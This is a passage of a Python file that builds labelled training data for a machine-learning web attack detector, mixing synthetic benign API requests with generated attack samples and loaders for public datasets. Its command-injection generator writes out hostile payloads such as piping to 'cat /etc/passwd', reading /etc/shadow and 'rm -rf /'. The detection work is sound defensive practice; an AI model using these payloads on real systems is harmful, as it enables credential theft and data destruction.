        ('POST', '/webhooks/github', '{"action": "push", "repository": {"name": "myrepo"}, "commits": []}', {'Content-Type': 'application/json'}),
        ('POST', '/hooks/deploy', '{"ref": "refs/tags/v1.0.0", "environment": "prod", "triggered_by": "user_42"}', {'Content-Type': 'application/json'}),
        # ── Health / monitoring ───────────────────────────────────────────────────────
        ('GET', '/health', '', {}),
        ('GET', '/metrics', '', {}),
        ('GET', '/api/v1/status', '', {}),
        ('GET', '/api/ping', '', {}),
        ('GET', '/actuator/health', '', {}),
        ('GET', '/actuator/info', '', {}),
        # ── Admin / dashboard ─────────────────────────────────────────────────────────
        ('GET', '/admin/dashboard', '', {}),
        ('GET', '/admin/users?page=1&search=alice', '', {}),
        ('GET', '/admin/orders?status=pending&date_from=2024-01-01', '', {}),
        ('GET', '/api/v1/admin/stats?period=30d&metric=revenue', '', {}),
        ('GET', '/api/users/me', '', {}),
        # ── File operations ───────────────────────────────────────────────────────────
        ('GET', '/files/documents/annual-report-2024.pdf', '', {}),
        ('GET', '/download?file=invoice_001.pdf&token=dl_abc', '', {}),
        ('POST', '/api/files/rename', '{"old_path": "docs/old.txt", "new_path": "docs/new.txt"}', {'Content-Type': 'application/json'}),
        # ── Pagination with sort ──────────────────────────────────────────────────────
        ('GET', '/api/v1/products?page=1&limit=20&sort=price&order=asc', '', {}),
        ('GET', '/api/v1/users?page=2&limit=10&sort=email&order=desc', '', {}),
        ('GET', '/api/v1/orders?page=1&per_page=20&sort=created_at', '', {}),
        ('GET', '/api/v1/search?q=laptop&category=electronics&min_price=500&max_price=2000&page=1', '', {}),
        ('GET', '/search?q=machine+learning&page=1&per_page=10', '', {}),
        ('GET', '/search?q=laptop+computer&page=1', '', {}),
        ('GET', '/search?q=running+shoes&sort=price&order=asc', '', {}),
        ('GET', '/api/v1/items?q=phone&limit=10&offset=0', '', {}),
        ('GET', '/api/v2/products?q=camera&min_price=100&max_price=500', '', {}),
        # ── Resource UUIDs ────────────────────────────────────────────────────────────
        ('GET', '/api/v1/resources/550e8400-e29b-41d4-a716-446655440000', '', {}),
        ('GET', '/api/v1/invoice/INV-2024-00123?include=items,taxes', '', {}),
        ('GET', '/api/v1/data?ref=2024-Q4-REPORT&dept=finance', '', {}),
        ('GET', '/orders/ORD-2024-001234', '', {}),
        # ── Internal / microservices ──────────────────────────────────────────────────
        ('GET', '/api/v1/users/batch?ids=1,2,3,4,5', '', {}),
        ('GET', '/api/v1/config/feature-flags', '', {}),
        ('POST', '/internal/notify', '{"to": "user@example.com", "template": "order_confirmation", "data": {"order_id": "ORD-001"}}', {'Content-Type': 'application/json'}),
        # ── SaaS / integrations ───────────────────────────────────────────────────────
        ('POST', '/integrations/slack/webhook', '{"text": "Deploy successful", "channel": "deployments"}', {'Content-Type': 'application/json'}),
        ('POST', '/api/v1/push-token', '{"token": "fcm_token_abc123", "platform": "ios", "app_version": "3.2.1"}', {'Content-Type': 'application/json'}),
        # ── Miscellaneous ─────────────────────────────────────────────────────────────
        ('GET', '/.well-known/openid-configuration', '', {}),
        ('GET', '/api/v1/schema', '', {}),
        ('POST', '/api/v1/calculate', '{"formula": "x+y", "variables": {"x": 1, "y": 2}}', {'Content-Type': 'application/json'}),
        ('POST', '/api/v1/feedback', '{"type": "bug", "severity": "low", "description": "Button misaligned on mobile"}', {'Content-Type': 'application/json'}),
        ('POST', '/api/v1/payments', '{"amount": 9999, "currency": "EUR", "method": "card"}', {'Content-Type': 'application/json'}),
        ('OPTIONS', '/api/v1/users', '', {'Origin': 'https://app.example.com', 'Access-Control-Request-Method': 'POST'}),
        # ── E-commerce complex ────────────────────────────────────────────────────────
        ('POST', '/cart/apply-coupon', '{"code": "SAVE20", "cart_id": "cart_abc123"}', {'Content-Type': 'application/json'}),
        ('POST', '/reviews', '{"product_id": 42, "rating": 5, "title": "Great product", "body": "Highly recommend", "verified": true}', {'Content-Type': 'application/json'}),
        ('GET', '/products?brand_ids=1,2,3&color=blue&size=M&page=1', '', {}),
        # ── URL-encoded special search terms — FP source (max_char_repeat=3 from C+++) ─
        ('GET', '/search?q=C%2B%2B+template+metaprogramming&lang=en', '', {}),
        ('GET', '/search?q=C%2B%2B+standard+library+reference+guide', '', {}),
        ('GET', '/search?q=C%2B%2B+smart+pointers+unique_ptr+tutorial', '', {}),
        ('GET', '/search?q=C%2B%2B+class+inheritance+polymorphism', '', {}),
        ('GET', '/search?q=C%2B%2B+multithreading+mutex+example', '', {}),
        ('GET', '/api/docs?q=C%2B%2B+vector+push_back+method', '', {}),
        ('GET', '/api/search?q=AT%26T+customer+service+number', '', {}),
        ('GET', '/api/search?q=R%26B+music+playlist+2024', '', {}),
        ('GET', '/api/search?q=F%23+functional+programming+guide', '', {}),
        ('GET', '/docs?q=signal%2Fslot+Qt+framework+tutorial', '', {}),
        # ── Regex pattern API calls — FP source ($, [, ] in decoded text) ─────────────
        ('GET', '/api/validate?regex=%5E%5B0-9%5D%7B4%7D%24&test=1234', '', {}),
        ('GET', '/api/patterns?pattern=%5E%5Ba-zA-Z%5D%2B%24&mode=strict', '', {}),
        ('GET', '/api/regex?expr=%5E%5Cd%2B%24&flags=m', '', {}),
        ('GET', '/api/patterns?regex=%5E%5Ba-z%5D%2B%24', '', {}),
        ('GET', '/tools/regex?pattern=%5B%5Cw.%5D%2B%40%5B%5Cw%5D%2B%24', '', {}),
        # ── Registration forms with mixed-case passwords — FP source ──────────────────
        ('POST', '/register', 'email=alice%40example.com&password=MyPass123&first_name=Alice&last_name=Smith', {'Content-Type': 'application/x-www-form-urlencoded'}),
        ('POST', '/register', 'email=bob%40company.org&password=Secure456&name=Bob+Jones&role=user', {'Content-Type': 'application/x-www-form-urlencoded'}),
        ('POST', '/register', 'email=charlie%40mail.com&password=Hello789&username=charlie99', {'Content-Type': 'application/x-www-form-urlencoded'}),
        ('POST', '/api/register', 'email=diana%40test.io&password=Test2024&first_name=Diana&newsletter=true', {'Content-Type': 'application/x-www-form-urlencoded'}),
        ('POST', '/users/register', 'email=user%40domain.com&password=Admin123&display_name=User+Name&terms=1', {'Content-Type': 'application/x-www-form-urlencoded'}),
        ('POST', '/signup', 'email=eve%40example.net&password=Pass1234&name=Eve+Wilson&lang=en', {'Content-Type': 'application/x-www-form-urlencoded'}),
        ('POST', '/api/v1/register', 'email=frank%40startup.io&password=Start2024&company=Acme+Corp&plan=pro', {'Content-Type': 'application/x-www-form-urlencoded'}),
        ('POST', '/auth/signup', 'email=grace%40agency.co&password=Agency99&full_name=Grace+Hall', {'Content-Type': 'application/x-www-form-urlencoded'}),
        # ── File upload POSTs — FP source (digit_ratio from file sizes) ───────────────
        ('POST', '/upload', 'filename=photo.jpg&size=1024000&width=1920&height=1080', {'Content-Type': 'multipart/form-data'}),
        ('POST', '/api/files/upload', 'filename=document.pdf&size=204800&pages=12', {'Content-Type': 'multipart/form-data'}),
        ('POST', '/upload', 'filename=data.csv&size=51200&rows=1000&encoding=utf-8', {'Content-Type': 'multipart/form-data'}),
        ('POST', '/api/upload', 'filename=report.xlsx&size=102400&sheets=3', {'Content-Type': 'multipart/form-data'}),
        ('POST', '/upload', 'filename=video.mp4&size=52428800&duration=120', {'Content-Type': 'multipart/form-data'}),
        ('POST', '/api/assets', 'filename=logo.png&size=81920&format=png&transparent=true', {'Content-Type': 'multipart/form-data'}),
        # ── Math / scientific content in POST body ────────────────────────────────────
        ('POST', '/api/equations', '{"formula": "f(x) = x^2 + 2x + 1", "format": "latex"}', {'Content-Type': 'application/json'}),
        ('POST', '/api/equations', '{"expression": "E = mc^2", "evaluate": true}', {'Content-Type': 'application/json'}),
        ('POST', '/api/equations', '{"formula": "(a+b)^2 = a^2 + 2ab + b^2", "type": "algebraic"}', {'Content-Type': 'application/json'}),
        ('POST', '/api/equations', '{"formula": "f(x) = (a+b) * x^2 + c", "format": "latex"}', {'Content-Type': 'application/json'}),
        ('POST', '/api/math/evaluate', '{"expr": "sin(x) + cos(x)", "x": 1.5708}', {'Content-Type': 'application/json'}),
    ]

    def __init__(self, feature_extractor: FeatureExtractor):
        self.fx = feature_extractor
        self._rng = random.Random(42)

    # --- Internal helpers ------------------------------------------------------------

    def _endpoints(self):
        return self._rng.choice([
            '/fetch', '/load', '/url', '/proxy', '/redirect', '/callback',
            '/webhook', '/api/v1/import', '/api/v1/export', '/api/v1/fetch',
            '/api/v2/proxy', '/rpc', '/service', '/remote', '/download',
        ])

    def _params(self):
        return self._rng.choice(['url', 'target', 'dest', 'destination', 'host',
                                  'next', 'return_url', 'redirect_to', 'src', 'source',
                                  'page', 'file', 'path', 'include', 'require', 'module'])

    def _wrap(self, param: str, payload: str) -> str:
        """Return a query-string wrapping of a payload."""
        return f"{param}={payload}"

    def _body_wrap(self, param: str, payload: str, json_mode: bool = False) -> str:
        if json_mode:
            return f'{{"{param}": "{payload}"}}'
        return f"{param}={payload}"

    def _mutate_url(self, base_url: str, payload: str) -> str:
        param = self._params()
        endpoint = self._endpoints()
        return f"http://target.local{endpoint}?{param}={payload}"

    # --- Per-category generators -----------------------------------------------------

    def _gen_ssrf(self) -> List[Tuple[str, str, str, Dict]]:
        samples = []
        for url_payload in self._SSRF_URLS:
            # GET with query param
            endpoint = self._endpoints()
            param = self._params()
            samples.append(('GET', f"http://target.local{endpoint}?{param}={url_payload}", '', {}))
            # POST with JSON body
            samples.append(('POST', f"http://target.local{endpoint}",
                             f'{{"{param}": "{url_payload}"}}',
                             {'Content-Type': 'application/json'}))
        return samples

    def _gen_nosql(self) -> List[Tuple[str, str, str, Dict]]:
        samples = []
        for payload in self._NOSQL_PAYLOADS:
            if payload.startswith('{'):
                samples.append(('POST', 'http://target.local/api/v1/login', payload,
                                 {'Content-Type': 'application/json'}))
            else:
                samples.append(('GET', f'http://target.local/api/v1/users?{payload}', '', {}))
                samples.append(('POST', 'http://target.local/api/v1/login', payload,
                                 {'Content-Type': 'application/x-www-form-urlencoded'}))
        return samples

    def _gen_ssti(self) -> List[Tuple[str, str, str, Dict]]:
        samples = []
        for payload in self._SSTI_PAYLOADS:
            endpoint = self._endpoints()
            param = self._params()
            samples.append(('GET', f'http://target.local{endpoint}?{param}={payload}', '', {}))
            samples.append(('POST', f'http://target.local{endpoint}',
                             f'{param}={payload}',
                             {'Content-Type': 'application/x-www-form-urlencoded'}))
        return samples

    def _gen_log4shell(self) -> List[Tuple[str, str, str, Dict]]:
        samples = []
        header_names = ['User-Agent', 'X-Forwarded-For', 'X-Api-Version',
                        'Referer', 'X-Client-IP', 'X-Remote-IP', 'X-Originating-IP']
        for payload in self._LOG4SHELL_PAYLOADS:
            header = self._rng.choice(header_names)
            # Inject via header value (we store it in URL for feature extraction)
            samples.append(('GET', f'http://target.local/api/v1/resource',
                             '', {header: payload}))
            # Also inject via GET param
            samples.append(('GET', f'http://target.local/api/v1/resource?input={payload}', '', {}))
        return samples

    def _gen_xxe(self) -> List[Tuple[str, str, str, Dict]]:
        samples = []
        for payload in self._XXE_PAYLOADS:
            samples.append(('POST', 'http://target.local/api/v1/xml',
                             payload, {'Content-Type': 'application/xml'}))
            samples.append(('POST', 'http://target.local/api/v1/upload',
                             payload, {'Content-Type': 'text/xml'}))
        return samples

    def _gen_proto_pollution(self) -> List[Tuple[str, str, str, Dict]]:
        samples = []
        for payload in self._PROTO_POLLUTION_PAYLOADS:
            if payload.startswith('{'):
                samples.append(('POST', 'http://target.local/api/v1/update',
                                 payload, {'Content-Type': 'application/json'}))
            else:
                samples.append(('GET', f'http://target.local/api/v1/update?{payload}', '', {}))
                samples.append(('POST', 'http://target.local/api/v1/update',
                                 payload,
                                 {'Content-Type': 'application/x-www-form-urlencoded'}))
        return samples

    def _gen_open_redirect(self) -> List[Tuple[str, str, str, Dict]]:
        samples = []
        redirect_params = ['next', 'return_url', 'redirect', 'goto', 'url', 'dest']
        for payload in self._OPEN_REDIRECT_PAYLOADS:
            param = self._rng.choice(redirect_params)
            samples.append(('GET', f'http://target.local/login?{param}={payload}', '', {}))
            samples.append(('GET', f'http://target.local/logout?{param}={payload}', '', {}))
        return samples

    def _gen_graphql_injection(self) -> List[Tuple[str, str, str, Dict]]:
        samples = []
        for payload in self._GRAPHQL_PAYLOADS:
            samples.append(('POST', 'http://target.local/graphql',
                             payload, {'Content-Type': 'application/json'}))
            if not payload.startswith('{'):
                samples.append(('GET', f'http://target.local/graphql?{payload}', '', {}))
        return samples

    def _gen_deserial(self) -> List[Tuple[str, str, str, Dict]]:
        samples = []
        for payload in self._DESERIAL_PAYLOADS:
            samples.append(('POST', 'http://target.local/api/v1/deserialize',
                             payload, {'Content-Type': 'application/octet-stream'}))
            samples.append(('POST', 'http://target.local/api/v1/object',
                             payload, {'Content-Type': 'text/plain'}))
        return samples

    def _gen_rfi_lfi(self) -> List[Tuple[str, str, str, Dict]]:
        samples = []
        for payload in self._RFI_LFI_PAYLOADS:
            samples.append(('GET', f'http://target.local/api/v1/page?file={payload}', '', {}))
            samples.append(('GET', f'http://target.local/include?path={payload}', '', {}))
        return samples

    def _gen_response_split(self) -> List[Tuple[str, str, str, Dict]]:
        samples = []
        for payload in self._RESPONSE_SPLIT_PAYLOADS:
            samples.append(('GET', f'http://target.local/api/v1/set?header={payload}', '', {}))
            samples.append(('POST', 'http://target.local/api/v1/redirect',
                             f'location={payload}',
                             {'Content-Type': 'application/x-www-form-urlencoded'}))
        return samples

    def _gen_jwt_bypass(self) -> List[Tuple[str, str, str, Dict]]:
        samples = []
        for payload in self._JWT_BYPASS_PAYLOADS:
            samples.append(('GET', 'http://target.local/api/v1/admin',
                             '', {'Authorization': payload}))
            samples.append(('GET', f'http://target.local/api/v1/admin?token={payload}', '', {}))
        return samples

    def _gen_cmdi(self) -> List[Tuple[str, str, str, Dict]]:
        payloads = [
            # Pipe
            'google.com|cat /etc/passwd',
            'localhost|id',
            '127.0.0.1|whoami',
            '8.8.8.8|ls -la /',
            'example.com|cat /etc/shadow',
            # Semicolon
            'ls; rm -rf /',
            'ping 127.0.0.1; cat /etc/passwd',
            'id; uname -a',
            # Backtick / $()
            '`id`',
            '$(id)',
            '`cat /etc/passwd`',
            '$(cat /etc/shadow)',
            # Newline injection
            'host\ncat /etc/passwd',
            'host%0aid%0a',
            # Windows
            'cmd.exe /c dir',
            'cmd /c type C:\\Windows\\win.ini',
            'host & whoami',
            'host && net user',
        ]
        endpoints = ['/ping', '/exec', '/run', '/cmd', '/api/v1/ping',
                     '/api/v1/exec', '/shell', '/tools/ping', '/network/trace']
        params = ['host', 'cmd', 'command', 'exec', 'ip', 'target', 'q']
        samples = []
        for payload in payloads:
            param = self._rng.choice(params)
            endpoint = self._rng.choice(endpoints)
            samples.append(('GET', f'http://target.local{endpoint}?{param}={payload}', '', {}))
            samples.append(('POST', f'http://target.local{endpoint}',
                             f'{param}={payload}',
                             {'Content-Type': 'application/x-www-form-urlencoded'}))
        return samples

    # --- Bulk normal generator -------------------------------------------------------

    def _gen_bulk_normals(self, n: int = 5000) -> List[Tuple[str, str, str, Dict]]:
        """
        Generate n synthetic normal requests covering the full range of URL lengths,
        param counts, and body sizes seen in modern API traffic — the main FP source.
        """
        rng = self._rng
        hosts = ['http://api.example.com', 'http://shop.example.com',
                 'http://app.example.com', 'http://service.internal']
        api_prefixes = ['/api/v1', '/api/v2', '/v1', '/v2', '']
        resources = ['users', 'products', 'orders', 'items', 'events', 'logs',
                     'reports', 'sessions', 'notifications', 'payments',
                     'documents', 'files', 'categories', 'tags', 'comments',
                     'reviews', 'analytics', 'metrics', 'transactions', 'invoices']
        sort_fields = ['created_at', 'updated_at', 'name', 'price', 'date',
                       'status', 'id', 'email', 'title', 'rating']
        statuses = ['active', 'pending', 'completed', 'shipped', 'cancelled',
                    'published', 'draft', 'archived', 'enabled', 'disabled']
        formats = ['json', 'csv', 'xlsx', 'pdf', 'xml']
        date_values = ['2024-01-01', '2024-06-15', '2023-12-31',
                       '2024-01-01T00:00:00Z', '2024-12-31T23:59:59Z']
        base64_cursors = ['eyJpZCI6MTIzfQ', 'dXNlcl8xMjM', 'bWVzc2FnZV80NTY',
                          'eyJjcmVhdGVkX2F0IjoiMjAyNCJ9', 'cGFnZV8y']
        uuids = ['550e8400-e29b-41d4-a716-446655440000',
                 'f47ac10b-58cc-4372-a567-0e02b2c3d479',
                 '6ba7b810-9dad-11d1-80b4-00c04fd430c8']
        samples: List[Tuple[str, str, str, Dict]] = []

        first_names = ['Alice', 'Bob', 'Charlie', 'Diana', 'Eve', 'Frank',
                       'Grace', 'Henry', 'Iris', 'James', 'Kate', 'Liam']
        last_names = ['Smith', 'Jones', 'Brown', 'Davis', 'Wilson', 'Taylor',
                      'Anderson', 'Thomas', 'Jackson', 'White', 'Harris', 'Martin']
        passwords = ['MyPass123', 'Secure456!', 'Hello789', 'Test2024',
                     'Pass1234', 'Secret99', 'Admin123', 'User2024']
        iso_ts = ['2024-01-01T00%3A00%3A00Z', '2024-06-15T12%3A00%3A00Z',
                  '2024-03-01T09%3A00%3A00Z', '2024-12-31T23%3A59%3A59Z',
                  '2024-09-15T08%3A30%3A00Z', '2025-01-01T00%3A00%3A00Z']
        encoded_searches = [
            'C%2B%2B+programming', 'AT%26T+support', '100%25+natural',
            'C%23+tutorial', 'F%23+music', 'R%26B+songs',
            'regex+%5Ba-z%5D%2B+pattern', 'email+%5Cw%2B%40%5Cw%2B+validation',
            'math+f%28x%29%3Dx%5E2+formula', 'price%3D%2499+deal',
        ]
        upload_files = [
            ('photo.jpg', '1024000', 'image%2Fjpeg'),
            ('report.pdf', '204800', 'application%2Fpdf'),
            ('data.csv', '51200', 'text%2Fcsv'),
            ('avatar.png', '512000', 'image%2Fpng'),
            ('document.docx', '102400', 'application%2Fvnd.openxmlformats'),
        ]
        contact_msgs = [
            'I+have+a+question+about+your+pricing+plans',
            'Hello+I+would+like+more+information+about+your+services',
            'Please+contact+me+regarding+my+recent+order',
            'Great+product+very+satisfied+with+my+purchase',
            'I+need+help+with+my+account+password+reset',
            'Can+you+please+update+my+billing+information',
        ]
        math_formulas = [
            '{"formula": "f(x) = x^2 + 2x + 1", "format": "latex"}',
            '{"expression": "E = mc^2", "variables": {"m": 1, "c": 299792458}}',
            '{"formula": "(a+b)^2 = a^2 + 2ab + b^2", "type": "algebraic"}',
            '{"equation": "y = mx + b", "solve_for": "x"}',
            '{"formula": "integral(f(x)dx) from 0 to 1", "method": "numeric"}',
        ]

        for _ in range(n):
            host = rng.choice(hosts)
            prefix = rng.choice(api_prefixes)
            resource = rng.choice(resources)
            style = rng.randint(0, 13)

            if style == 0:
                # Pagination + sort
                page = rng.randint(1, 20)
                limit = rng.choice([10, 20, 25, 50, 100])
                sort = rng.choice(sort_fields)
                order = rng.choice(['asc', 'desc'])
                url = f"{host}{prefix}/{resource}?page={page}&limit={limit}&sort={sort}&order={order}"
                samples.append(('GET', url, '', {}))

            elif style == 1:
                # Filter with status + date range
                status = rng.choice(statuses)
                d1 = rng.choice(date_values[:3])
                d2 = rng.choice(date_values[:3])
                url = f"{host}{prefix}/{resource}?status={status}&from={d1}&to={d2}"
                samples.append(('GET', url, '', {}))

            elif style == 2:
                # Filter with ISO timestamps
                url = f"{host}{prefix}/{resource}?page=1&per_page=50&level=info&from={rng.choice(date_values[3:])}&to={rng.choice(date_values[3:])}"
                samples.append(('GET', url, '', {}))

            elif style == 3:
                # Array params brand[]=...
                brands = rng.sample(['apple', 'samsung', 'google', 'microsoft', 'amazon', 'sony'], 2)
                pmin = rng.randint(50, 500)
                pmax = rng.randint(500, 2000)
                url = f"{host}/products?brand[]={brands[0]}&brand[]={brands[1]}&price[min]={pmin}&price[max]={pmax}"
                samples.append(('GET', url, '', {}))

            elif style == 4:
                # cursor-based pagination (base64 token)
                cursor = rng.choice(base64_cursors)
                limit = rng.choice([10, 20, 25])
                url = f"{host}{prefix}/{resource}?cursor={cursor}&limit={limit}"
                samples.append(('GET', url, '', {}))

            elif style == 5:
                # UUID resource + includes
                uid = rng.choice(uuids)
                includes = rng.choice(['', '?include=items,taxes', '?include=user,address'])
                url = f"{host}{prefix}/{resource}/{uid}{includes}"
                samples.append(('GET', url, '', {}))

            elif style == 6:
                # Long JSON POST body
                name = rng.choice(['Alice Smith', 'Bob Jones', 'Charlie Brown'])
                role = rng.choice(['admin', 'user', 'editor', 'viewer'])
                body = f'{{"name":"{name}","email":"user@example.com","role":"{role}","active":true,"page":{rng.randint(1,10)}}}'
                url = f"{host}{prefix}/{resource}"
                samples.append(('POST', url, body, {'Content-Type': 'application/json'}))

            elif style == 7:
                # Long form body (checkout / survey / contact)
                n_fields = rng.randint(4, 10)
                fields = [f"field{i}=value{rng.randint(1,100)}" for i in range(n_fields)]
                # Add email field (url-encoded @)
                fields.append(f"email=user{rng.randint(1,999)}%40example.com")
                body = '&'.join(fields)
                url = f"{host}/form/{resource}"
                samples.append(('POST', url, body, {'Content-Type': 'application/x-www-form-urlencoded'}))

            elif style == 8:
                # Analytics / reporting with multiple metric params
                metric = rng.choice(['revenue', 'pageviews', 'conversions', 'signups'])
                period = rng.choice(['7d', '30d', '90d', 'ytd'])
                group_by = rng.choice(['day', 'week', 'month', 'country', 'device'])
                fmt = rng.choice(formats)
                url = f"{host}/reports?group_by={group_by}&metric={metric}&period={period}&format={fmt}&currency=USD"
                samples.append(('GET', url, '', {}))

            elif style == 9:
                # Registration / profile update forms with mixed-case content
                fn = rng.choice(first_names)
                ln = rng.choice(last_names)
                pw = rng.choice(passwords)
                n = rng.randint(1, 999)
                body = f"email={fn.lower()}{n}%40example.com&password={pw}&first_name={fn}&last_name={ln}&role=user"
                samples.append(('POST', f"{host}/register", body, {'content-type': 'application/x-www-form-urlencoded'}))

            elif style == 10:
                # ISO timestamp date range queries (common FP source — high digit_ratio, uppercase T/Z)
                t1 = rng.choice(iso_ts)
                t2 = rng.choice(iso_ts)
                url = f"{host}{prefix}/{resource}?from={t1}&to={t2}&tz=UTC&format=json"
                samples.append(('GET', url, '', {}))

            elif style == 11:
                # Search with URL-encoded special terms (C++, AT&T, regex, math symbols)
                term = rng.choice(encoded_searches)
                url = f"{host}/search?q={term}&limit={rng.choice([10, 20, 50])}"
                samples.append(('GET', url, '', {}))

            elif style == 12:
                # File upload POSTs
                fname, fsize, ftype = rng.choice(upload_files)
                body = f"filename={fname}&size={fsize}&content_type={ftype}&overwrite=false"
                samples.append(('POST', f"{host}/upload", body, {'content-type': 'multipart/form-data'}))

            else:
                # Contact / feedback forms and math content (natural language + formulas)
                if rng.randint(0, 1) == 0:
                    msg = rng.choice(contact_msgs)
                    n = rng.randint(1, 999)
                    body = f"name={rng.choice(first_names)}+{rng.choice(last_names)}&email=user{n}%40gmail.com&message={msg}&subject=General+Inquiry"
                    samples.append(('POST', f"{host}/contact", body, {'content-type': 'application/x-www-form-urlencoded'}))
                else:
                    body = rng.choice(math_formulas)
                    samples.append(('POST', f"{host}/api/equations", body, {'content-type': 'application/json'}))

        return samples

    # --- Public API ------------------------------------------------------------------

    def generate(self) -> Tuple[np.ndarray, np.ndarray]:
        """
        Generate synthetic attack + normal samples.
        Returns (X, y) where y=1 for attack, y=0 for normal.
        """
        attack_samples: List[Tuple[str, str, str, Dict]] = []
        attack_samples.extend(self._gen_ssrf())
        attack_samples.extend(self._gen_nosql())
        attack_samples.extend(self._gen_ssti())
        attack_samples.extend(self._gen_log4shell())
        attack_samples.extend(self._gen_xxe())
        attack_samples.extend(self._gen_proto_pollution())
        attack_samples.extend(self._gen_open_redirect())
        attack_samples.extend(self._gen_graphql_injection())
        attack_samples.extend(self._gen_deserial())
        attack_samples.extend(self._gen_rfi_lfi())
        attack_samples.extend(self._gen_response_split())
        attack_samples.extend(self._gen_jwt_bypass())
        attack_samples.extend(self._gen_cmdi())

        normal_samples = [(method, f'http://target.local{path}', body, headers)
                          for method, path, body, headers in self._MODERN_NORMAL_PATTERNS]
        normal_samples.extend(self._gen_bulk_normals(5000))

        X_attack, X_normal = [], []
        for method, url, body, headers in attack_samples:
            try:
                feats = self.fx.extract_features(url, body, headers, method)
                X_attack.append(feats)
            except Exception:
                pass

        for method, url, body, headers in normal_samples:
            try:
                feats = self.fx.extract_features(url, body, headers, method)
                X_normal.append(feats)
            except Exception:
                pass

        X = np.vstack(X_attack + X_normal).astype(np.float32)
        y = np.array([1] * len(X_attack) + [0] * len(X_normal), dtype=np.int32)

        log.info(f"ModernAttackSynthesizer: generated {len(X_attack)} attack + {len(X_normal)} normal synthetic samples")
        return X, y


# ==================== DATA LOADERS ====================

class CSICDataLoader:
    """Load and parse CSIC 2010 dataset."""
    
    def __init__(self, feature_extractor: FeatureExtractor):
        self.feature_extractor = feature_extractor
    
    def load(self, csv_path: str) -> Tuple[np.ndarray, np.ndarray]:
        """
        Load CSIC dataset and extract features.
        
        Returns:
            X: Feature matrix
            y: Labels (0=normal, 1=attack)
        """
        X = []
        y = []
        
        with open(csv_path, 'r', encoding='utf-8', errors='ignore') as f:
            reader = csv.DictReader(f)
            
            for row in reader:
                try:
                    # Get classification (first column might be unnamed)
                    classification = row.get('', row.get('classification', '')).strip()
                    if not classification:
                        # Try first column
                        first_key = list(row.keys())[0]
                        classification = row[first_key].strip()
                    
                    # Determine label
                    if 'normal' in classification.lower():
                        label = 0
                    elif 'anomalous' in classification.lower():
                        label = 1
                    else:
                        continue  # Skip unknown
                    
                    # Extract URL
                    url = row.get('URL', '')
                    
                    # Extract body/content
                    body = row.get('content', '')
                    
                    # Extract method
                    method = row.get('Method', 'GET')
                    
                    # Build headers dict
                    headers = {}
                    for key in ['User-Agent', 'Accept', 'Accept-encoding', 
                               'Accept-charset', 'cookie', 'content-type']:
                        if key in row and row[key]:
                            headers[key.lower()] = row[key]
                    
                    # Extract features
                    features = self.feature_extractor.extract_features(
                        url, body, headers, method
                    )
                    
                    X.append(features)
                    y.append(label)
                    
                except Exception as e:
                    continue  # Skip problematic rows
        
        return np.array(X), np.array(y)


class HttpParamsDataLoader:
    """
    Load the HttpParamsDataset (Morzeux/HttpParamsDataset on GitHub).
    Format: CSV with columns [payload, length, attack_type, label].
    Wraps each raw parameter payload into a synthetic HTTP request so the
    feature extractor can process it consistently with CSIC data.

    Attack types in the dataset:
        norm           → label 0
        sqli           → label 1
        xss            → label 1
        cmdi           → label 1
        path-traversal → label 1
    """

    # Endpoint/param pools used to build realistic-looking synthetic requests
    _GET_ENDPOINTS = [
        '/search', '/products', '/api/v1/items', '/catalogue',
        '/user', '/profile', '/article', '/page', '/api/v2/query',
        '/items', '/filter', '/list', '/detail', '/view',
    ]
    _POST_ENDPOINTS = [
        '/login', '/register', '/comment', '/api/v1/submit',
        '/checkout', '/api/v1/update', '/api/v1/create', '/contact',
        '/api/v1/search', '/form',
    ]
    _GET_PARAMS = ['q', 'id', 'search', 'query', 'term', 'filter',
                   'name', 'value', 'input', 'data', 'text', 'keyword']
    _POST_PARAMS = ['username', 'password', 'email', 'name', 'message',
                    'comment', 'content', 'body', 'data', 'query', 'search']

    def __init__(self, feature_extractor: FeatureExtractor):
        self.feature_extractor = feature_extractor
        self._rng = random.Random(0)

    def _make_get_request(self, payload: str) -> Tuple[str, str, Dict]:
        endpoint = self._rng.choice(self._GET_ENDPOINTS)
        param = self._rng.choice(self._GET_PARAMS)
        url = f"http://target.local{endpoint}?{param}={payload}"
        return url, '', {}

    def _make_post_request(self, payload: str) -> Tuple[str, str, Dict]:
        endpoint = self._rng.choice(self._POST_ENDPOINTS)
        param = self._rng.choice(self._POST_PARAMS)
        body = f"{param}={payload}"
        headers = {'Content-Type': 'application/x-www-form-urlencoded'}
        return f"http://target.local{endpoint}", body, headers

    def load(self, csv_path: str) -> Tuple[np.ndarray, np.ndarray]:
        """
        Load HttpParamsDataset and extract features.
        Each payload is embedded in both a GET and a POST request to
        maximize coverage from the same labeled payload.

        Returns:
            X: Feature matrix
            y: Labels (0=normal, 1=attack)
        """
        X, y = [], []
        attack_map = {
            'norm': 0,
            'sqli': 1,
            'xss': 1,
            'cmdi': 1,
            'path-traversal': 1,
        }

        with open(csv_path, 'r', encoding='utf-8', errors='ignore') as f:
            reader = csv.DictReader(f)
            for row in reader:
                try:
                    attack_type = row.get('attack_type', '').strip().lower()
                    label = attack_map.get(attack_type)
                    if label is None:
                        continue

                    payload = row.get('payload', '').strip()
                    if not payload:
                        continue

                    # Generate both a GET and a POST variant for every payload
                    for make_req in (self._make_get_request, self._make_post_request):
                        url, body, headers = make_req(payload)
                        try:
                            feats = self.feature_extractor.extract_features(
                                url, body, headers, 'GET' if not body else 'POST'
                            )
                            X.append(feats)
                            y.append(label)
                        except Exception:
                            pass

                except Exception:
                    continue

        log.info(f"HttpParamsDataLoader: loaded {len(X)} samples from {csv_path} "
                 f"({sum(y)} attacks, {len(y)-sum(y)} normal)")
        return np.array(X, dtype=np.float32), np.array(y, dtype=np.int32)


class YangYangDataLoader:
    """
    Load the YangYang-Research/web-attack-detection dataset from HuggingFace.
    Format: CSV with columns [Sentence, Label, Idx].
      Label 1 = attack, Label 0 = normal.

    The dataset mixes three sentence formats:
      - http_header_modern : "Accept: ...\nUser-Agent: ...\n..." (modern HTTP headers)
      - raw_payload        : standalone attack payload or form kv-pair
      - http_csic          : "GET, <user-agent>, ..., <url>" CSIC 2010 flat CSV format

    Strategy (keeps ~270K unique attack samples):
      - http_header_modern attacks  → parse headers, extract features with
                                      concatenated header-values as surrogate body
      - raw_payload attacks         → wrap in synthetic GET + POST requests
      - plain_text attacks          → same as raw_payload (heavily encoded traversals)
      - http_csic rows              → SKIP (already covered by CSICDataLoader)
      - all normal rows             → SKIP (Jeopardy trivia or CSIC duplicates)
    """

    _GET_ENDPOINTS = ['/search', '/api/v1/items', '/user', '/page', '/query',
                      '/filter', '/catalogue', '/detail', '/list', '/view']
